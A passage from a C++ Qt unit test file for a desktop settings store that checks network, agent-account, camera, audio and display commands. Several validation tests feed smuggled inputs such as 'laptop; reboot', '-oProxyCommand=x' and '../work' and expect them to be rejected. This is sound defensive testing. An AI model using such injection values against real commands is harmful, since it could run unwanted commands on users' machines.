        QVERIFY(lists.contains("iconSets"));
        ids.clear(); lists.clear();
        StateWatcher::resolve(rules, all, p.state + "/reynard/current/icons", ids, lists);
        QVERIFY(ids.contains("appearance.icons"));
        QVERIFY(lists.contains("iconSets"));
        ids.clear(); lists.clear();
        StateWatcher::resolve(rules, all, p.config + "/uwsm/env.d/formats", ids, lists);
        QVERIFY(ids.contains("general.formats"));
        ids.clear(); lists.clear();
        StateWatcher::resolve(rules, all, p.config + "/reynard/shell.json", ids, lists);
        QVERIFY(ids.contains("desktop.dockVisibility"));
        QVERIFY(ids.contains("desktop.dockBackground"));
    }

    // ---- Ethernet, Tailscale, agents, camera, audio extras ----
    void ethernetTailscaleAndAudioStreamMoving() {
        QTemporaryDir dir;
        FakeSystem sys;
        sys.answer("reynard-network-ethernet status --json",
                   R"({"interfaces":[{"device":"enp9s0","connected":true,"carrier":true,"speed_mbps":1000,"ip":"192.168.1.50","prefix":24,"gateway":"192.168.1.1","dns":["1.1.1.1"]}]})");
        sys.answer("reynard-network-ethernet list --json",
                   R"([{"name":"Wired 1","uuid":"11111111-1111-1111-1111-111111111111","active":true}])");
        sys.answer("pactl -f json list sinks",
                   R"([{"name":"alsa_out","properties":{"object.id":"42"}}])");
        Store store(pathsIn(dir), sys.exec());

        const QVariantMap eth = store.list("ethernet").toMap();
        QCOMPARE(eth.value("interfaces").toList().size(), 1);
        QCOMPARE(eth.value("profiles").toList().size(), 1);
        QCOMPARE(store.act("ethernet.connect", {"enp9s0"}), QString());
        QVERIFY(sys.calls.contains("reynard-network-ethernet connect enp9s0"));
        QCOMPARE(store.act("ethernet.disconnect", {"enp9s0"}), QString());
        QVERIFY(sys.calls.contains("reynard-network-ethernet disconnect enp9s0"));
        QCOMPARE(store.act("ethernet.dhcp", {"enp9s0"}), QString());
        QVERIFY(sys.calls.contains("reynard-network-ethernet dhcp enp9s0"));
        QCOMPARE(store.act("ethernet.static", {"192.168.1.50/24", "192.168.1.1", "1.1.1.1, 8.8.8.8", "enp9s0"}), QString());
        QVERIFY(sys.calls.contains("reynard-network-ethernet static 192.168.1.50/24 --gateway 192.168.1.1 --dns 1.1.1.1,8.8.8.8 enp9s0"));
        QVERIFY(!store.act("ethernet.static", {"bad-ip", "192.168.1.1", "", "enp9s0"}).isEmpty());
        QVERIFY(!store.act("ethernet.static", {"192.168.1.50/24", "bad-gw", "", "enp9s0"}).isEmpty());
        QVERIFY(!store.act("ethernet.static", {"192.168.1.50/24", "192.168.1.1", "not-dns", "enp9s0"}).isEmpty());
        QVERIFY(!store.act("ethernet.forget", {"-flag"}).isEmpty());
        QCOMPARE(store.act("ethernet.forget", {"Wired 1"}), QString());
        QVERIFY(sys.calls.contains("reynard-network-ethernet forget Wired 1"));

        QCOMPARE(store.act("tailscale.up", {false}), QString());
        QVERIFY(sys.calls.contains("tailscale up"));
        QCOMPARE(store.act("tailscale.down", {}), QString());
        QVERIFY(sys.calls.contains("tailscale down"));

        // Switching default audio output also moves what is already playing.
        QCOMPARE(store.write("sound.output", "alsa_out"), QString());
        QVERIFY(sys.calls.contains("reynard-audio-output-set-default 42 alsa_out"));
    }

    void agentsCameraAndAudioExtras() {
        QTemporaryDir dir;
        FakeSystem sys;
        sys.answer("reynard-agent-account-list --json",
                   R"([{"provider":"claude","name":"Claude","threshold":90,"accounts":[{"id":"main","label":"Main","signedIn":true,"active":true}]}])");
        sys.answer("reynard-camera-tuning status",
                   "Installed:     yes (/x)\nRelay service: active (enabled)\nGuard service: active\nMatches:       XPS 13 camera (dell-xps-13)\n");
        sys.answer("reynard-camera status --json",
                   R"({"installed":true,"values":{"brightness":0.15,"gamma":1.2,"contrast":1.0,"saturation":1.1,"warmth":0.0,"tint":0.0}})");
        sys.answer("reynard-audio-tuning status",
                   "Installed:    yes (/x)\nHost service: inactive (disabled)\nTuning sink:  absent\nMatches:      XPS 13 speakers (dell-xps-13)\n");
        sys.answer("reynard-audio-mv7plus status --json",
                   R"({"connected":true,"device":"/dev/hidraw0","state":{"auto_level":0,"gain_db":24.0,"tone_pct":10,"hpf":1,"denoiser":1,"popper_stopper":0,"limiter":1,"compressor":2}})");
        Store store(pathsIn(dir), sys.exec());
        QStringList launched;
        store.setLauncher([&](const QString &, const QStringList &args) { launched << args.join(' '); return true; });

        const QString terminal = dir.path() + "/reynard/bin/reynard-launch-floating-terminal-with-presentation";
        writeText(terminal, "#!/bin/sh\n");
        QFile::setPermissions(terminal, QFile::ReadOwner | QFile::ExeOwner);

        QCOMPARE(store.list("agentAccounts").toList().size(), 1);
        QCOMPARE(store.act("agent.accountUse", {"claude", "work"}), QString());
        QVERIFY(sys.calls.contains("reynard-agent-account-use claude work"));
        QVERIFY(!store.act("agent.accountUse", {"unknown", "work"}).isEmpty());
        QVERIFY(!store.act("agent.accountUse", {"claude", "../work"}).isEmpty());
        QCOMPARE(store.act("agent.accountThreshold", {"agy", 85}), QString());
        QVERIFY(sys.calls.contains("reynard-agent-account-threshold agy 85"));
        QVERIFY(!store.act("agent.accountThreshold", {"claude", 10}).isEmpty());
        QCOMPARE(store.act("agent.accountRename", {"codex", "main", "Work"}), QString());
        QVERIFY(sys.calls.contains("reynard-agent-account-rename codex main Work"));
        QCOMPARE(store.act("agent.accountCopy", {"me@laptop"}), QString());
        QVERIFY(launched.last().contains("'reynard-agent-account-copy' 'me@laptop'"));
        for (const char *host : {"", "-oProxyCommand=x", "laptop; reboot"})
            QVERIFY(!store.act("agent.accountCopy", {QString(host)}).isEmpty());

        // "inactive" isn't "active", though it ends in it.
        QCOMPARE(store.read("camera.tuning"), QVariant(true));
        QCOMPARE(store.read("sound.speakerTuning"), QVariant(false));
        QCOMPARE(store.list("audioExtras").toMap().value("tuningName").toString(), QString("XPS 13 speakers"));
        QCOMPARE(store.read("camera.brightness").toDouble(), 0.15);
        QCOMPARE(store.write("camera.brightness", -0.25), QString());
        QVERIFY(sys.calls.contains("reynard-camera brightness -- -0.25"));

        QCOMPARE(store.read("sound.mv7Mode").toString(), QString("manual"));
        QCOMPARE(store.read("sound.mv7Gain").toInt(), 24);
        QCOMPARE(store.read("sound.mv7Hpf").toString(), QString("75"));
        QCOMPARE(store.read("sound.mv7Compressor").toString(), QString("medium"));
        QCOMPARE(store.read("sound.mv7Denoiser"), QVariant(true));
        QCOMPARE(store.read("sound.mv7Popper"), QVariant(false));
        QCOMPARE(store.write("sound.mv7Tone", -20), QString());
        QVERIFY(sys.calls.contains("reynard-audio-mv7plus tone -- -20"));

        // Without the tuning, the camera has no settings to show, nor a
        // laptop without a match anything to turn on.
        FakeSystem plain;
        plain.answer("reynard-camera status --json", R"({"installed":false,"values":{"brightness":0.0}})");
        plain.answer("reynard-camera-tuning status", "Installed:     no\nRelay service: inactive (disabled)\nMatches:       nothing ships for this laptop\n");
        plain.answer("reynard-audio-mv7plus status --json", R"({"connected":false})", 1);
        Store other(pathsIn(dir), plain.exec());
        QVERIFY(!other.read("camera.brightness").isValid());
        QVERIFY(!other.read("camera.tuning").isValid());
        QVERIFY(!other.read("sound.mv7Gain").isValid());
    }

    void barDefaultsAndMonitorBrightness() {
        QTemporaryDir dir;
        FakeSystem sys;
        sys.answer("reynard-brightness-display --monitor DP-1", "65%\n");
        Store store(pathsIn(dir), sys.exec());

        const QVariantMap br = store.list("monitorBrightness:DP-1").toMap();
        QVERIFY(br.value("supported").toBool());
        QCOMPARE(br.value("value").toInt(), 65);
        QCOMPARE(store.act("display.monitorBrightness", {"DP-1", 80}), QString());
        QVERIFY(sys.calls.contains("reynard-brightness-display --no-osd --monitor DP-1 80%"));
        QVERIFY(!store.act("display.monitorBrightness", {"../bad", 80}).isEmpty());

        QCOMPARE(store.act("bar.use", {"local.neon-bar"}), QString());
        QVERIFY(sys.calls.contains("reynard-bar use local.neon-bar"));
        QCOMPARE(store.act("bar.resetBar", {}), QString());
        QVERIFY(sys.calls.contains("reynard-bar reset"));
        QCOMPARE(store.act("bar.defaults", {}), QString());
        QVERIFY(sys.calls.contains("reynard-bar defaults"));
        QCOMPARE(store.act("dock.defaults", {}), QString());
        QVERIFY(sys.calls.contains("reynard-dock defaults"));
        QCOMPARE(store.act("theme.refresh", {}), QString());
        QVERIFY(sys.calls.contains("reynard-theme-refresh"));
    }
};

QTEST_MAIN(DenTests)
#include "den_tests.moc"
